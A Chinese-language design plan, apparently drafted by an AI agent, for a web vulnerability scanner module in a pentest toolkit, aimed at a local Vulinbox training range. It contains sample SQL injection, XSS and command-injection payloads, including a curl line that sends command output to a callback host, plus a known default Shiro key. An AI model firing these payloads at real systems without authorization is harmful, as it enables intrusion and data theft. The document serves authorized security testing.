# web-vuln-scan 子工具新增方案

| 项 | 值 |
|---|---|
| 方案作者 | 主 Agent |
| 起始日期 | 2026-06-29 |
| 目标版本 | DarkHunter v1.2.0 (子工具数 20 → 21) |
| 靶场 | http://127.0.0.1:9909/ (Vulinbox, yaklang.io AI 训练靶场) |
| 决策记录 | 用户确认 "全包 12 类型 + 黑盒 fuzz + Vulinbox preset 验证" (2026-06-29) |

---

## 一、背景与动机

### 1.1 现状

DarkHunter 当前 20 个子工具 (6 recon + 14 brute) 全部就位,v1.0.0 已推送 GitHub。
但**全部 14 个 brute 都是 "凭据爆破" 类** (mysql/redis/ssh/web/mssql/postgres/mongodb/smb/rdp/vnc/snmp/ftp/telnet + brute-reuse),覆盖范围集中在 **"已知服务 + 弱口令"** 场景,缺失:

- **web 应用层漏洞扫描** (SQL 注入 / XSS / SSRF / 命令注入 / SSTI / 反序列化 / Shiro / JWT 算法绕过 / 文件上传 / 认证绕过 / 加密表单 / 敏感信息泄漏)
- **逻辑漏洞探测** (订单遍历 / IDOR / IP 伪造)

web-brute 只能做 **"已知登录端点 + 凭据枚举"**,**不能做 web 应用漏洞扫描**。

### 1.2 触发条件

用户本地起 Vulinbox 靶场 (http://127.0.0.1:9909/),请求按开发约束新增 web 漏洞扫描模块。
Vulinbox 是 yaklang.io 出品的 AI Agent 训练靶场,涵盖 12 大类 web 漏洞,共 **157 个 URL / 80+ 漏洞用例**,是天然的测试靶场。

### 1.3 关键决策记录 (2026-06-29 用户确认)

| 决策项 | 选项 | 选择 |
|---|---|---|
| 漏洞范围 | P0(4 类型) / P0+P1(8 类型) / 全包(12 类型) | **全包 12 类型** |
| 扫描架构 | 只黑盒 / 黑盒+Vulinbox preset / 集成进 web-brute | **黑盒为主 + Vulinbox preset** |

---

## 二、Vulinbox 场景映射 (12 大类)

按 router tree 整理 (实际抓到 157 URL,归并为 12 大类):

| # | 漏洞类型 | Vulinbox 路由 | 案例数 | 检测复杂度 |
|---|---|---|---|---|
| 1 | **SQL 注入** | `/user/id*` `/user/post/*` `/user/name*` `/user/limit/*` | 20 | 中 (boolean/time/error/UNION) |
| 2 | **XSS** | `/xss/echo` `/xss/js/*` `/xss/attr/*` `/xss/cookie/*` | 17 | 低 (反射检测) |
| 3 | **SSRF + 重定向** | `/ssrf/in-*` `/ssrf/json-*` `/ssrf/rebinding/*` `/ssrf/redirect/*` | 14 | 中 (out-of-band + 状态码) |
| 4 | **命令注入** | `/exec/ping/{bash,shlex}` | 2 | 低 (time/error) |
| 5 | **SSTI / 表达式注入** | `/expr/injection` | 1 | 中 (模板引擎指纹) |
| 6 | **反序列化 (Fastjson/Jackson)** | `/fastjson/*` (8 路由) | 8 | 高 (JDK 版本差异) |
| 7 | **Shiro 反序列化** | `/shiro/cbc` `/shiro/gcm` | 2 | 高 (AES key 枚举) |
| 8 | **JWT 算法绕过** | `/jwt/{safe-login,unsafe-login1,unsafe-login2}` | 3 | 中 (alg=none / 弱密钥) |
| 9 | **文件上传** | `/upload/main` (含 NullByte/MIME/文件头/CVE-2017-15715) | 5 | 高 (multipart) |
| 10 | **认证绕过** | `/vul/auth-bypass/{safe,unsafe}` | 2 | 低 (302/200 状态判定) |
| 11 | **前端加密表单** | `/crypto/*` (HMAC-SHA256/RSA/AES-ECB/AES-CBC/GCM) | 9 | 极高 (需 JS 解密逻辑) |
| 12 | **敏感信息泄漏** | `/swagger/*` `/sensitive/*` | 6 | 低 (跟 scan-dir 重叠) |

---

## 三、设计决策

### 3.1 命名: `web-vuln-scan`

**不集成进 web-brute**,理由:
- web-brute 是 "登录爆破" (凭据枚举),web-vuln-scan 是 "应用漏洞扫描" (payload 注入) — **职责不同**
- web-brute 7 轮调优已锁定 (73/73 verify),加新 flag 风险高
- 注册表 `darkhunter/subtool_registry.py` 加 1 条 SubToolDef 即可,无侵入

CLI 名: **`web-vuln-scan`** (跟 web-brute 平级对齐,DashHunter 子工具 20 → 21)

### 3.2 架构: 黑盒 fuzz + Vulinbox preset 双轨

```
                         ┌───────────────────────────────┐
                         │  web_vuln_scan.py (CLI 入口) │
                         └───────────────┬───────────────┘
                                         │
                  ┌──────────────────────┼──────────────────────┐
                  │                      │                      │
        ┌─────────▼──────────┐  ┌────────▼─────────┐  ┌────────▼──────────┐
        │ 12 个协议层 utils  │  │  黑盒主循环       │  │  Vulinbox preset  │
        │ (sqli/xss/ssrf/   │  │  (ThreadPool    │  │  (verify 脚本独立 │
        │  cmdi/ssti/deser/ │  │   + fuzz dict)   │  │   写,不走 CLI)    │
        │  shiro/jwt/...)   │  │                  │  │                   │
        └────────────────────┘  └──────────────────┘  └───────────────────┘
```

**两条独立路径**:
1. **生产路径** (`web-vuln-scan` CLI): 用户给 URL + 参数名,黑盒 fuzz,自动检测
2. **回归路径** (`verify_web_vuln_vulinbox.py`): 写死的 Vulinbox 47 个精准案例,作为 baseline 锁

### 3.3 范围: 全包 12 类型 (用户决定)

**P0 (本次方案交付,完整 12 类型)**:
- 12 个协议层 utils (每个 150-400 行,合计 ~3000 行)
- CLI 主框架 (~800 行)
- 字典 10 个 (sqli/xss/ssrf/cmdi/ssti/deser/shiro/jwt/upload/crypto)
- 集成 (subtool_registry / i18n / dict_loader / brute/tools/__init__)
- 8 个 verify 脚本

**P1 (后续可迭代,不在本方案)**:
- 12 类型高级检测模式 (深度 fuzz / OOB callback / 组合攻击)
- Websocket / SSE 主动探测
- CVE-PoC 集成 (除 CVE-2023-40023 / CVE-2017-15715 默认覆盖)

**P2 (长期)**:
- AI Agent 自动利用 (用户上传 Vulinbox preset 后自动选择攻击链)

---

## 四、CLI 接口规范

### 4.1 命令格式

```bash
# 黑盒扫描: 给 URL + 参数,自动 fuzz 检测 SQL 注入
darkhunter web-vuln-scan --target http://target.com \\
    --path /user/id --method GET --param id \\
    --vuln-type sql \\
    --output vul.txt

# 批量漏洞类型
darkhunter web-vuln-scan --target http://target.com \\
    --vuln-type sql,xss,ssrf \\
    --threads 5 --delay 0.1

# 直接运行 (跳过 darkhunter dispatch)
python brute/web_vuln_scan.py -T http://127.0.0.1:9909 \\
    --vuln-type all -t 5
```

### 4.2 参数列表 (与 web-brute 对齐的 4 件套)

| 参数 | 必填 | 默认 | 说明 |
|---|---|---|---|
| `--target` / `-T` | ✅ | — | 目标 URL (http://host:port 或 host) |
| `--path` | 否 | `/` | 起始路径,配合 `--method` `--param` 检测 |
| `--method` | 否 | `GET` | HTTP 方法 (GET/POST/PUT/...) |
| `--param` | 否 | — | 参数名 (如 `id`),多个用 `,` 分隔 |
| `--vuln-type` | 否 | `all` | 漏洞类型: `sql,xss,ssrf,cmdi,ssti,deser,shiro,jwt,upload,authbypass,crypto,sensitive` |
| `--payload-file` | 否 | 内置 | 自定义 payload 字典 (单列,每行 1 条) |
| `--threads` / `-t` | 否 | 5 | 并发线程数 (WAF 场景降到 1-3) |
| `--delay` | 否 | 0.0 | 每次请求间隔 (秒) |
| `--max-errors` | 否 | 100 | 错误上限,达停 |
| `--probe-rate-limit` | 否 | False | 启动时 OPTIONS 探测 WAF/rate-limit |
| `--waf-mode` | 否 | `off` | WAF 处理: `off`/`auto`/`probe` |
| `--output` / `-o` | 否 | `web_vuln_{target}_{ts}.txt` | 结果落盘路径 |
| `-v` / `--verbose` | 否 | False | INFO 级日志 (默认 WARNING) |
| `--quiet` | 否 | False | 只打命中 + 摘要 |
| `--no-color` | 否 | False | 关闭 ANSI 颜色 |
| `--dry-run` | 否 | False | 只打印 payload,不实际发请求 |

### 4.3 输出格式 (落盘 `result_writer.save_result`)

```
[VULN-HIT] type=SQLi url=http://target/user/id?id=1' payload=1' OR '1'='1 evidence=MySQL syntax error at column 5 status=500
[VULN-SUSPECT] type=XSS url=http://target/search?q=<script>alert(1)</script> evidence=reflected unescaped status=200
[SAFE] type=SQLi url=http://target/safe?id=1 evidence=no error / no time diff
[ERROR] type=SQLi url=http://target/user?id=1 reason=connection reset (HTTP 000)
```

落盘走 `tools/result_writer.py`,自动 chmod 0600 / icacls,密码字段自动 mask。

### 4.4 退出码契约 (与 web-brute 完全一致)

| 退出码 | 含义 |
|---|---|
| 0 | 扫描完成 / 未发现漏洞 |
| 1 | 落盘失败 (`--output` 写盘 OSError) |
| 2 | 参数错 (argparse / `_validate_args` / 字典不存在 / 字典为空) |

---

## 五、12 个协议层设计 (P0 全包)

每个 utils 文件结构对齐 `brute/tools/web_utils.py` (web-brute 协议层范式):

### 5.1 sqli_utils.py (SQL 注入)

```python
def detect_sqli(url: str, param: str, method: str, payload: str) -> SqliResult:
    """发送 1 个 payload,返回 SqliResult 4 态 (FOUND/SUSPECTED/SAFE/ERROR).

    检测策略 (4 类):
    - boolean-based:  ' OR 1=1 -- vs ' OR 1=2 --,响应长度差异 > 阈值
    - time-based:     ' OR SLEEP(3) -- ,响应时间 > 3s
    - error-based:    响应含 SQL 错误关键字 (MySQL/PG/MSSQL/Oracle)
    - UNION-based:    ' UNION SELECT NULL,NULL -- ,列数探测成功
    """
```

字典: `wordlists/sqli_payloads.txt` (~50 行,涵盖 4 类检测)
### 5.2 xss_utils.py (XSS)

```python
def detect_xss(url: str, param: str, method: str) -> XssResult:
    """反射检测: payload 含 uniq marker,响应 body 含未转义的 marker.

    检测类型:
    - 反射型 (reflected):  payload 直接出现在 HTML 源码
    - DOM 型:  注入到 on*/href/src/attr (Vulinbox 用例)
    - Cookie:  payload 通过 Cookie 注入 (Vulinbox b64-json 用例)
    """
```

字典: `wordlists/xss_payloads.txt` (~40 行)

### 5.3 ssrf_utils.py (SSRF + 开放重定向)

```python
def detect_ssrf(url: str, param: str, method: str, callback_host: str) -> SsrfResult:
    """OOB (out-of-band) 检测: payload 含 callback URL,等待 callback 命中.

    Vulinbox 检测策略:
    - 内网 IP 探测: payload 改 127.0.0.1 / 169.254.169.254,看是否返回内网资源
    - DNS rebinding 模拟: 短域名解析到 127.0.0.1
    - 开放重定向:  Location header 含 user-controlled URL

    简化版 (P0 不做真实 OOB callback): 用 server 返回内容长度判定
    """
```

字典: `wordlists/ssrf_targets.txt` (~30 行,内网 IP/端口/callback URL)

### 5.4 cmdi_utils.py (命令注入)

```python
def detect_cmdi(url: str, param: str, method: str) -> CmdiResult:
    """命令注入检测 (Bash / Shlex 两种解析):
    - 'time-based: sleep 3 / ping -c 3 127.0.0.1
    - error-based: ; id / | id / `id`
    - out-of-band: curl http://callback/$(id)
    """
```

字典: `wordlists/cmdi_payloads.txt` (~20 行)

### 5.5 ssti_utils.py (SSTI / 表达式注入)

```python
def detect_ssti(url: str, param: str, method: str) -> SstiResult:
    """模板引擎指纹 + 表达式注入:
    - Jinja2/Twig/Freemarker/Thymeleaf/Velocity/Smarty
    - payload: {{7*7}} / ${7*7} / #{7*7} / <%= 7*7 %>
    - 响应含 49 或 错误含模板引擎关键字
    """
```

字典: `wordlists/ssti_payloads.txt` (~30 行)

### 5.6 deser_utils.py (Fastjson / Jackson 反序列化)

```python
def detect_deser(url: str, param: str, method: str) -> DeserResult:
    """Java 反序列化检测:
    - Fastjson: @type 字段触发 autoType (1.2.24-1.2.80)
    - Jackson: enableDefaultTyping 启用时 polymorphicDeserialization
    - payload 含 JNDI lookup (lowVersion)/TemplatesImpl chain (1.2.48+)
    """
```

字典: `wordlists/deser_payloads.txt` (~30 行)

### 5.7 shiro_utils.py (Shiro 反序列化)

```python
def detect_shiro(url: str) -> ShiroResult:
    """Shiro 反序列化检测 (CBC + GCM 两种默认 key 枚举):
    - 探测 rememberMe cookie 是否被设置
    - 用 ~10 个已知默认 key (kPH+bIxk5D2deZiIxcaaaA== 等)
    - 加密已知 payload 后 Set-Cookie,看响应差异
    """
```

字典: `wordlists/shiro_keys.txt` (~10 行)

### 5.8 jwt_utils.py (JWT 算法绕过)

```python
def detect_jwt(url: str) -> JwtResult:
    """JWT 算法绕过检测:
    - 抓 Authorization 头的 JWT
    - alg=none 改 header 重放
    - 弱密钥爆破 (wordlists/jwt-secrets, ~100 弱密钥)
    - 响应含 "Internal Server Error" / 状态码 500 / "key" 字段 (unsafe-login2)
    """
```

字典: 复用现有 `wordlists/jwt-secrets.txt` (若有,否则新增)

### 5.9 upload_utils.py (文件上传)

```python
def detect_upload(url: str, file_field: str) -> UploadResult:
    """文件上传漏洞检测 (multipart/form-data):
    - 基础: 上传 .txt 含 PHP/JSP 后缀
    - NullByte 截断: file.php%00.txt
    - MIME 伪造: Content-Type: image/png + 含 PHP 代码
    - 文件头检查: 缺 GIF89a / PNG header
    - CVE-2017-15715: Apache HTTPD 换行解析 (newline in filename)
    """
```

字典: `wordlists/upload_payloads.txt` (~20 行)

### 5.10 auth_bypass_utils.py (认证绕过)

```python
def detect_auth_bypass(url: str, login_url: str) -> AuthBypassResult:
    """认证绕过检测:
    - 暴力遍历: 直接访问 protected 路径,看是否 200 (unsafe)
    - 越权: 带 victim cookie 访问 admin path
    - 路径绕过: /admin vs /Admin vs /admin/ vs /admin.
    """
```

无字典 (基于路径枚举,内嵌路径列表)

### 5.11 crypto_utils.py (前端加密表单绕过)

```python
def detect_crypto_form(url: str, form_field: str) -> CryptoResult:
    """前端加密表单检测 (CryptoJS.AES/RSA/HMAC):
    - 抓页面 JS,定位 CryptoJS.AES.encrypt / RSA encrypt
    - 提取 key (硬编码 / 服务器传输)
    - 加密已知 payload 后 POST,看 SQLi/命令注入是否回显
    - Vulinbox 用例:
        - /crypto/sign/hmac/sha256 (验签,绕过客户端 HMAC)
        - /crypto/sign/rsa/hmacsha256 (RSA + HMAC 双签)
        - /crypto/js/lib/aes/ecb/sqli/bypass (ECB 加密的 SQLi)
    """
```

字典: `wordlists/crypto_js_libs.txt` (~10 个 CryptoJS / jsencrypt 库特征)

### 5.12 sensitive_utils.py (敏感信息泄漏)

```python
def detect_sensitive(url: str) -> SensitiveResult:
    """敏感信息泄漏检测:
    - 跟 scan-dir 重叠 (OpenAPI 2.0/3.0/Swagger UI/Git Repository)
    - Vulinbox 用例: /sensitive/v1/swagger.json, /sensitive/v2/swagger.json, /sensitive/website
    - 复用 tools/dict_loader.PATH_SENSITIVE_DICT
    """
```

字典: 复用 `wordlists/sensitive_paths.txt` (scan-dir 已用)

---

## 六、字典规范

按 [[project-wordlist-enrichment-2026-06-28]] 规范:

| 文件 | 内容 | 行数 | .gitignore |
|---|---|---|---|
| `sqli_payloads.txt` | SQL 注入 payload (boolean/time/error/UNION) | ~50 | ✅ |
| `xss_payloads.txt` | XSS payload (reflected/DOM/Cookie) | ~40 | ✅ |
| `ssrf_targets.txt` | 内网 IP/端口 + callback URL | ~30 | ❌ (公开) |
| `cmdi_payloads.txt` | 命令注入 payload | ~20 | ✅ |
| `ssti_payloads.txt` | SSTI payload | ~30 | ✅ |
| `deser_payloads.txt` | Fastjson/Jackson payload | ~30 | ✅ |
| `shiro_keys.txt` | Shiro 默认 KEY | ~10 | ❌ (公开弱口令惯例) |
| `upload_payloads.txt` | 文件上传 payload | ~20 | ✅ |
| `crypto_js_libs.txt` | 加密库指纹 | ~10 | ❌ (公开) |

`.gitignore` 模式追加 5 条 (`*_payloads.txt` 不入,`*_keys.txt`/`*_targets.txt` 入)。

字典加载走 `tools/dict_loader.load_payload_list(path)` (新增 helper)。

---

## 七、4 件套 + WAF + 退出码契约

完全沿用 [[project-web-tuning]] / [[project-waf-detection-design]] 已锁定的契约:

### 7.1 4 件套

- 落盘: `tools/result_writer.save_result` (POSIX 0600 + Windows icacls)
- -v/--quiet: `_set_log_level(WARNING/INFO/disable)` 对齐 web-brute
- Ctrl+C: `KeyboardInterrupt` 干净退出,exit 130 (与 scan-* 对齐)
- 4 态枚举: `FOUND` / `SUSPECTED` / `SAFE` / `ERROR` (新增 SUSPECTED,因为漏洞扫描不像爆破能 100% 确认)

### 7.2 WAF opt-in (与 web-brute 一致)

- `--waf-mode off` (默认): 不探测,用户已知 WAF
- `--waf-mode auto`: 启动 OPTIONS 探测 rate limit,429 → 自动加 delay
- `--probe-rate-limit`: 强制 opt-in 探测 (跟 web-brute 同名 flag)

### 7.3 退出码 (与 web-brute 完全一致)

| 退出码 | 含义 |
|---|---|
| 0 | 扫描完成 / 未发现漏洞 |
| 1 | 落盘失败 |
| 2 | 参数错 (argparse / 字典不存在 / 字典为空) |

---

## 八、verify 矩阵

按 [[project-web-tuning]] 7 轮 + 73 verify 范式,本次新工具配 8 个 verify:

| # | 脚本 | 维度 | 静态验证点 |
|---|---|---|---|
| 1 | `verify_round_web_vuln1.py` | 字典 + epilog | 6 |
| 2 | `verify_round_web_vuln2.py` | 退出码契约 | 8 |
| 3 | `verify_round_web_vuln3.py` | 并发 + 节流 | 5 |
| 4 | `verify_round_web_vuln4.py` | 异常细化 | 8 |
| 5 | `verify_round_web_vuln5.py` | 4 件套 + GBK/UTF-8 | 7 |
| 6 | `verify_round_web_vuln6.py` | WAF 探测 + UA | 7 |
| 7 | `verify_round_web_vuln7.py` | 参数审计 + CLI 异常矩阵 | 6 + 32 |
| 8 | `verify_web_vuln_vulinbox.py` | **Vulinbox preset 47 案例 e2e** | 47 × 4 = 188 |
| **合计** | | | **~265 验证点** |

Vulinbox preset 47 案例映射:
- SQL 注入: 20 (5 safe 案例必须 SAFE,15 unsafe 必须 FOUND/SUSPECTED)
- XSS: 17 (3 safe,14 unsafe)
- SSRF: 8 (1 safe,7 unsafe;重定向 6 个并入)
- 命令注入: 2 (2 unsafe)

合计 47 案例,每个验证点 4 维 × 47 = 188 checks。

---

## 九、集成点

5 个集成文件改动 (与 [[project-phase1-internal-bruteforce]] 范式对齐):

### 9.1 `darkhunter/subtool_registry.py` (+1 SubToolDef)

```python
# === v1.2.0 (2026-06-29) web 漏洞扫描 ===
SubToolDef("web-vuln-scan", "brute.web_vuln_scan", "web_vuln_scan_desc", CATEGORY_BRUTE),
```

### 9.2 `darkhunter/i18n.py` (+1 i18n key × 2 lang)

```python
"web_vuln_scan_desc": "Web 应用漏洞扫描 (SQL/XSS/SSRF/命令注入/SSTI/反序列化/Shiro/JWT/上传/认证绕过/加密表单/敏感信息泄漏)",
```

### 9.3 `tools/dict_loader.py` (+10 PATH_* + 1 helper)

```python
PATH_SQLI_PAYLOADS = PROJECT_ROOT / "wordlists" / "sqli_payloads.txt"
PATH_XSS_PAYLOADS = PROJECT_ROOT / "wordlists" / "xss_payloads.txt"
PATH_SSRF_TARGETS = PROJECT_ROOT / "wordlists" / "ssrf_targets.txt"
PATH_CMDI_PAYLOADS = PROJECT_ROOT / "wordlists" / "cmdi_payloads.txt"
PATH_SSTI_PAYLOADS = PROJECT_ROOT / "wordlists" / "ssti_payloads.txt"
PATH_DESER_PAYLOADS = PROJECT_ROOT / "wordlists" / "deser_payloads.txt"
PATH_SHIRO_KEYS = PROJECT_ROOT / "wordlists" / "shiro_keys.txt"
PATH_UPLOAD_PAYLOADS = PROJECT_ROOT / "wordlists" / "upload_payloads.txt"
PATH_CRYPTO_JS_LIBS = PROJECT_ROOT / "wordlists" / "crypto_js_libs.txt"

def load_payload_list(path) -> list[str]:
    """加载 payload 字典 (单列,空行 / # 开头跳过)."""
```

### 9.4 `brute/tools/__init__.py` (+12 模块到 _LOCAL)

```python
_LOCAL = {
    # ... 现有 ...
    "sqli_utils": _import_local("sqli_utils"),
    "xss_utils": _import_local("xss_utils"),
    "ssrf_utils": _import_local("ssrf_utils"),
    "cmdi_utils": _import_local("cmdi_utils"),
    "ssti_utils": _import_local("ssti_utils"),
    "deser_utils": _import_local("deser_utils"),
    "shiro_utils": _import_local("shiro_utils"),
    "jwt_utils": _import_local("jwt_utils"),
    "upload_utils": _import_local("upload_utils"),
    "auth_bypass_utils": _import_local("auth_bypass_utils"),
    "crypto_utils": _import_local("crypto_utils"),
    "sensitive_utils": _import_local("sensitive_utils"),
}
```

### 9.5 `.gitignore` (+5 条)

```
# === DarkHunter web-vuln-scan 字典 (2026-06-29) ===
wordlists/sqli_payloads.txt
wordlists/xss_payloads.txt
wordlists/cmdi_payloads.txt
wordlists/ssti_payloads.txt
wordlists/deser_payloads.txt
wordlists/upload_payloads.txt
# 公开弱口令 / 公开利用链 不入:
# shiro_keys.txt / ssrf_targets.txt / crypto_js_libs.txt (公开)
```

---

## 十、subagent 拆分 + 工作量

按 [[project-darkhunter-subagent-strategy]] 3-agent 模式,主 Agent 负责整合:

### 10.1 拆分 (3 subagent 并行)

| agent | 范围 | 文件数 | 行数估 |
|---|---|---|---|
| **agent-recon** | 协议层 1-4 (sqli/xss/ssrf/cmdi) + 字典 1-4 | 4 utils + 4 dict | ~1200 |
| **agent-vuln** | 协议层 5-8 (ssti/deser/shiro/jwt) + 字典 5-7 | 4 utils + 3 dict | ~1200 |
| **agent-misc** | 协议层 9-12 (upload/authbypass/crypto/sensitive) + 字典 8-10 | 4 utils + 3 dict | ~1400 |
| **主 Agent** | CLI 主框架 + 集成 + verify + Vulinbox preset | 1 cli + 5 integrate + 8 verify | ~2000 |

### 10.2 时间估算

| 阶段 | 工作 | 时间 |
|---|---|---|
| 1. 方案 + 用户 review | (本次) | 0.5 day ✅ |
| 2. 3 subagent 并行实现 | agent-recon / agent-vuln / agent-misc | 2.0 day (并行) |
| 3. 主 Agent 整合 | CLI 主框架 + 集成 + subtool_registry + i18n + dict_loader | 0.5 day |
| 4. verify 矩阵 | 8 个 verify_round_web_vuln*.py | 1.0 day |
| 5. Vulinbox preset e2e | verify_web_vuln_vulinbox.py + 调优 | 0.5 day |
| 6. 跨模块回归 + 文档 | 38 个 verify 全跑 + 写 README | 0.5 day |
| **总计** | | **~4.5 day** |

### 10.3 风险与缓解

| 风险 | 缓解 |
|---|---|
| 12 类型工作量可能超 4.5 天 | 优先级: P0(8 类型)→ P1(剩 4 类型)分两批交付 |
| Shiro/JWT 需要专门库 | 优先用标准库 (jwt 库已支持),Shiro 走自实现 AES |
| Fastjson payload 因 JDK 版本失效 | 多版本 payload 数组,逐个试 |
| CryptoJS 加密表单需 JS 执行 | 优先用 requests-html / node 子进程,或纯 Python 复刻 CryptoJS.AES |
| Vulinbox e2e 47 案例部分可能误报 | 4 态设计 + SUSPECTED 兜底,人工 review |
| 12 个字典可能不全 | 优先覆盖 P0,缺的部分用通用 payload 兜底 |

---

## 十一、交付清单 (P0 完成时)

```
新增 (32 文件):
├── brute/
│   ├── web_vuln_scan.py               # CLI 主入口
│   └── tools/
│       ├── sqli_utils.py              # 协议层 1
│       ├── xss_utils.py               # 协议层 2
│       ├── ssrf_utils.py              # 协议层 3
│       ├── cmdi_utils.py              # 协议层 4
│       ├── ssti_utils.py              # 协议层 5
│       ├── deser_utils.py             # 协议层 6
│       ├── shiro_utils.py             # 协议层 7
│       ├── jwt_utils.py               # 协议层 8
│       ├── upload_utils.py            # 协议层 9
│       ├── auth_bypass_utils.py       # 协议层 10
│       ├── crypto_utils.py            # 协议层 11
│       └── sensitive_utils.py         # 协议层 12
├── wordlists/
│   ├── sqli_payloads.txt              # 字典 1
│   ├── xss_payloads.txt               # 字典 2
│   ├── ssrf_targets.txt               # 字典 3
│   ├── cmdi_payloads.txt              # 字典 4
│   ├── ssti_payloads.txt              # 字典 5
│   ├── deser_payloads.txt             # 字典 6
│   ├── shiro_keys.txt                 # 字典 7
│   ├── upload_payloads.txt            # 字典 8
│   └── crypto_js_libs.txt             # 字典 9
└── verify_round_web_vuln*.py (8 个)

修改 (5 文件):
├── darkhunter/subtool_registry.py    # +1 SubToolDef
├── darkhunter/i18n.py                # +1 i18n key × 2
├── tools/dict_loader.py              # +10 PATH_* + 1 helper
├── brute/tools/__init__.py           # +12 模块到 _LOCAL
└── .gitignore                        # +5 条

文档 (1 文件):
└── document/开发计划(方案)/2026-06-29-web-vuln-scan-新增方案.md  # 本文档
```

---

## 十二、回滚策略

若 P0 实施中发现范围过大 / 风险不可控:

1. **缩范围回滚**: 砍掉 4 个高级类型 (Shiro / JWT / Crypto / Upload),保留 8 类型基础版
2. **分两批交付**: P0 (8 类型) → P1 (剩 4 类型),v1.2.0 + v1.3.0 两个版本
3. **代码保留**: 已实现的协议层代码保留,只是不注册到 subtool_registry,后续 v1.3.0 直接注册

---

## 十三、关联

- 基线: [[project-top-infra-baseline]] (v1.0.0 锁定,本次方案 v1.2.0 增量)
- Phase 1 范式: [[project-phase1-internal-bruteforce]] (9 个新 brute 范式)
- web-brute 7 轮调优: [[project-web-tuning]] (4 件套 + 退出码契约 + verify 矩阵范式)
- WAF 设计: [[project-waf-detection-design]] (opt-in + auto + probe 3 模式)
- 字典规范: [[project-wordlist-enrichment-2026-06-28]] (.gitignore 模式)
- Subagent 拆分: [[project-darkhunter-subagent-strategy]] (3-agent 互不冲突)
- Vulinbox 路由表: 见第二节 12 类映射

---

## 十四、确认签字

- [ ] 用户已 review 本方案
- [ ] 用户已确认范围 (全包 12 类型) 和架构 (黑盒 + preset)
- [ ] 用户已确认 subagent 拆分 (3-agent 并行 + 主 Agent 整合)
- [ ] 用户已确认时间估算 (4.5 天)